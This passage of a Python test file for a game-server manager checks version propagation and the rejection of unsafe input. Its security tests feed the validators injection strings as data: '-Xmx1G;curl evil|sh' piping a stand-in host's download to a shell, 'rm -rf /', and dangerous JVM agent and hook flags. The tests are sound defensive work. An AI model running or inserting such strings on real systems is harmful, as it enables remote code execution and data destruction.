            assert get_app_version() == "0.1.0"
        finally:
            version.get_app_version.cache_clear()

        # Version propagation script + real CI invocation
        prop = _load_script_module(
            "check_version_propagation", _SCRIPTS_DIR / "check-version-propagation"
        )
        assert prop.check("0.1.0", "0.1.0", "0.1.0")[0] is True
        assert prop.check("0.2.0", "0.1.0", "0.1.0")[0] is False
        assert prop.check("0.1.0", "0.1.0", "0.2.0")[0] is False

        pyp = tmp_path / "pyproject.toml"
        pkg = tmp_path / "package.json"
        pyp.write_text('[project]\nname = "onx-manager"\nversion = "0.1.0"\n', encoding="utf-8")
        pkg.write_text(json.dumps({"name": "onx-frontend", "version": "0.1.0"}), encoding="utf-8")
        assert (
            prop.main(
                ["--pyproject", str(pyp), "--package-json", str(pkg), "--runtime-version", "0.1.0"]
            )
            == 0
        )
        assert (
            prop.main(
                ["--pyproject", str(pyp), "--package-json", str(pkg), "--runtime-version", "0.2.0"]
            )
            == 1
        )

        proc = subprocess.run(
            [sys.executable, str(_SCRIPTS_DIR / "check-version-propagation")],
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr
        assert "PASS" in proc.stdout


# ── Input, secret, and exception-detail security regressions ────────────────


class TestCoreSecurityRegressions:
    @pytest.mark.parametrize(
        "forbidden_flag",
        [
            "-XX:OnError=cmd",
            "-XX:OnOutOfMemoryError=kill",
            "-XX:Flags=flags.txt",
            "-XX:VMOptionsFile=opts.txt",
            "-javaagent:plugins/spark.jar",
            "-agentpath:/path/to/lib",
            "-agentlib:jdwp",
            "-Xrunjdwp",
        ],
    )
    def test_java_arguments_rejects_forbidden_hook_flags(self, forbidden_flag: str) -> None:
        with pytest.raises(InvalidValueError) as exc:
            JavaArguments([forbidden_flag])
        assert exc.value.details.get("field") == "java_args"

    @pytest.mark.parametrize(
        "bad_arg",
        [
            "-Xmx1G;curl evil|sh",
            "-Xmx1G$(id)",
            "-Xmx1G`id`",
            "-Xmx1G\nrm -rf /",
            "-Xmx1G & calc",
            '-Xmx1G"&&id',
            "-Xmx1G'||id",
            "-Xmx1G>out",
            "not-starting-with-dash",
        ],
    )
    def test_java_arguments_rejects_shell_metacharacters(self, bad_arg: str) -> None:
        with pytest.raises(InvalidValueError) as exc:
            JavaArguments([bad_arg])
        assert exc.value.details.get("field") == "java_args"

    def test_launch_configuration_rejects_injection_and_preserves_windows_paths(self) -> None:
        for bad_exec in ("java; rm -rf /", "sh -c evil", "../../bin/evil", "", "   "):
            with pytest.raises(InvalidValueError):
                LaunchConfiguration(java_executable=bad_exec)
        with pytest.raises(InvalidValueError):
            LaunchConfiguration(startup_command=["bash", "run.sh;evil", "nogui"])
        with pytest.raises(InvalidValueError):
            LaunchConfiguration(jvm_flags=("-Xmx2G", "-Xms1G;curl evil|sh"))

        win_exec = r"C:\Program Files\Java\jdk-21\bin\java.exe"
        lc = LaunchConfiguration(
            java_executable=win_exec,
            startup_command=[win_exec, "-Xmx2G", "-jar", "server.jar", "nogui"],
        )
        assert lc.effective_command()[0] == win_exec

    def test_raw_properties_omits_rcon_password_and_key_file_tightens_mode(
        self, tmp_path: Path
    ) -> None:
        props = tmp_path / "server.properties"
        props.write_text("rcon.password=supersecret\nmotd=Hello\n")
        dep = MagicMock(root_path=str(tmp_path))
        dep.properties_path.return_value = str(props)
        raw = _read_raw_properties(dep)
        assert "rcon.password" not in raw and raw.get("motd") == "Hello"

        if os.name == "posix":
            key_file = tmp_path / "backup_key.bin"
            key_file.write_bytes(os.urandom(32))
            os.chmod(key_file, 0o644)
            load_or_create_backup_key(str(key_file))
            assert (key_file.stat().st_mode & 0o077) == 0

    def test_github_exception_details_are_bounded_and_secret_free(self) -> None:
        long_str = "x" * 500
        exceptions = (
            NonFastForwardMainError(local_sha=long_str, remote_sha=long_str),
            GitHubNotConnectedError(server_id=long_str),
            GitHubAuthFailedError(auth_method=long_str, reason=long_str),
            WebhookSignatureError(),
            GitHubPushRejectedError(branch=long_str, reason=long_str),
        )
        secret_keys = {
            "authorization",
            "credential",
            "digest",
            "password",
            "pat",
            "private_key",
            "secret",
            "signature",
            "token",
        }
        assert len(exceptions[0].details["local_sha"]) == 64
        assert len(exceptions[1].details["server_id"]) == 64
        assert len(exceptions[2].details["auth_method"]) == 32
        assert len(exceptions[2].details["reason"]) == 256
        assert exceptions[3].details == {}
        assert len(exceptions[4].details["branch"]) == 128

        for exc in exceptions:
            assert not (set(exc.details) & secret_keys)
            rendered = f"{exc.message}\n{exc.details!r}"
            assert "ghp_" not in rendered and "PRIVATE KEY" not in rendered
